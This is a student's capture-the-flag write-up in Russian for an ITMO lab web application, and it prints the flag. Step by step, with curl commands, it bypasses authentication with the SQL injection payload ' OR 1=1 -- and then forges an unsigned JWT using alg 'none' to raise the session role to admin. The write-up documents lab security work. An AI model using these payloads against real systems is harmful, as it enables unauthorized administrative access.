## Флаг

```
ITMO{sql_injection_to_unsigned_jwt_admin}
```

Скриншот админ-панели с флагом: [admin_flag.png](admin_flag.png)

![Admin area with flag](admin_flag.png)

---
## Студент Якимов Даниил, M4106

## Разведка

На главной странице — форма входа `POST /login` и две защищённые ссылки:
`/profile` и `/admin`. Без сессии обе отдают `302 → /`.

```bash
curl -i http://89.169.160.128:8080/profile   # 302 Location: /
curl -i http://89.169.160.128:8080/admin     # 302 Location: /
```

Обычный вход с неверными данными возвращает `Invalid username or password.`,
cookie не выдаётся.

## Шаг 1. SQL Injection — обход аутентификации

Логин уязвим к SQL-инъекции в поле `username`. Полезная нагрузка с хеш-комментарием
выдала ошибку БД, раскрыв, что движок — **SQLite**:

```bash
curl --data-urlencode "username=admin'#" --data-urlencode "password=x" \
     http://89.169.160.128:8080/login
# -> Database error: unrecognized token: "#"
```

Запрос вида `SELECT ... FROM users WHERE username='<INPUT>' AND password='...'`
обходится классическим payload (см. PayloadsAllTheThings → *SQL Injection / Auth Bypass*):

```bash
curl -i --data-urlencode "username=' OR 1=1 -- " --data-urlencode "password=x" \
     http://89.169.160.128:8080/login
```

Результат — `302 Location: /profile` и установка cookie:

```
Set-Cookie: auth=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIi...; HttpOnly; SameSite=Lax
```

Инъекция вернула первую строку таблицы (`sub=1`, `username=student`, `role=user`).
`/profile` доступен, но `/admin` отдаёт **403 Forbidden** — нужна роль `admin`.

## Шаг 2. JWT — неподписанный токен (`alg: none`)

Cookie `auth` — это JWT. Декодируем его части (base64url):

```
header : {"alg":"none","typ":"JWT"}
payload: {"sub":"1","username":"student","name":"ITMO Student","role":"user","iat":1781968104}
```

Ключевая уязвимость: **алгоритм `none`**, а подпись (третья часть) пустая —
сервер принимает токен без проверки подписи (см. PayloadsAllTheThings →
*JSON Web Token / "none" algorithm*). Значит, содержимое токена можно подделать.

Меняем `"role":"user"` → `"role":"admin"` и пересобираем токен `header.payload.`
(с завершающей точкой и пустой подписью):

```bash
b64url_enc(){ printf '%s' "$1" | base64 | tr '+/' '-_' | tr -d '='; }
HDR='{"alg":"none","typ":"JWT"}'
PLD='{"sub":"1","username":"student","name":"ITMO Student","role":"admin","iat":1781968104}'
TOK="$(b64url_enc "$HDR").$(b64url_enc "$PLD")."
```

## Шаг 3. Получение флага

Отправляем подделанный токен на `/admin`:

```bash
curl -H "Cookie: auth=$TOK" http://89.169.160.128:8080/admin
```

Ответ `200 OK`, в теле — флаг:

```
ITMO{sql_injection_to_unsigned_jwt_admin}
```

---